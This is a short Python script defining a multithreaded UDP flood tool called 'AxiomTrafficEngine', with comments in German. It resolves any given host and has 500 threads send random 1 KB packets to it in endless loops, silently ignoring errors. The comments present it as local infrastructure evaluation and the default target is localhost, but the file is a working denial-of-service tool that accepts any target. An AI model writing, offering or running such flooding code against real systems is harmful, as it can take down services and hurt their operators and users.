import os
import sys
import time
import socket
import threading
import multiprocessing
from random import _urandom

class AxiomTrafficEngine:
    def __init__(self, target_host, target_port, worker_intensity):
        self.target_host = target_host
        self.target_port = target_port
        self.intensity = worker_intensity
        self.resolved_ip = None
        self.is_running = False
        self._lock = threading.Lock()
        self.total_payloads_sent = multiprocessing.Value('i', 0)

    def _resolve_target(self):
        try:
            self.resolved_ip = socket.gethostbyname(self.target_host)
        except socket.gaierror:
            sys.exit(1)

    def _generate_raw_payload(self):
        # Generiert hochgradig unstrukturierte, zufällige Byte-Muster zur maximalen Puffer-Auslastung
        return _urandom(1024)

    def _execute_socket_flooding(self):
        payload = self._generate_raw_payload()
        while self.is_running:
            try:
                # Kombination aus Low-Level-Sockets für minimale Overhead-Latenz
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65535)
                
                # Kontinuierlicher, ungepufferter I/O-Stream
                sock.sendto(payload, (self.resolved_ip, self.target_port))
                with self._lock:
                    self.total_payloads_sent.value += 1
            except socket.error:
                # Schneller Reset bei Verbindungsabbrüchen ohne Log-Spamming
                pass
            finally:
                try:
                    sock.close()
                except:
                    pass

    def deploy_engine(self):
        self._resolve_target()
        self.is_running = True
        workers = []
        
        # Nutzen der maximalen Thread-Dichte pro CPU-Kern
        for _ in range(self.intensity):
            thread = threading.Thread(target=self._execute_socket_flooding)
            thread.daemon = True
            workers.append(thread)
            thread.start()

        try:
            while self.is_running:
                time.sleep(0.5)
        except KeyboardInterrupt:
            self.is_running = False

if __name__ == "__main__":
    # Standardkonfiguration für die lokale Infrastruktur-Evaluierung
    TARGET = "127.0.0.1"
    PORT = 80
    THREADS = 500

    engine = AxiomTrafficEngine(TARGET, PORT, THREADS)
    engine.deploy_engine()
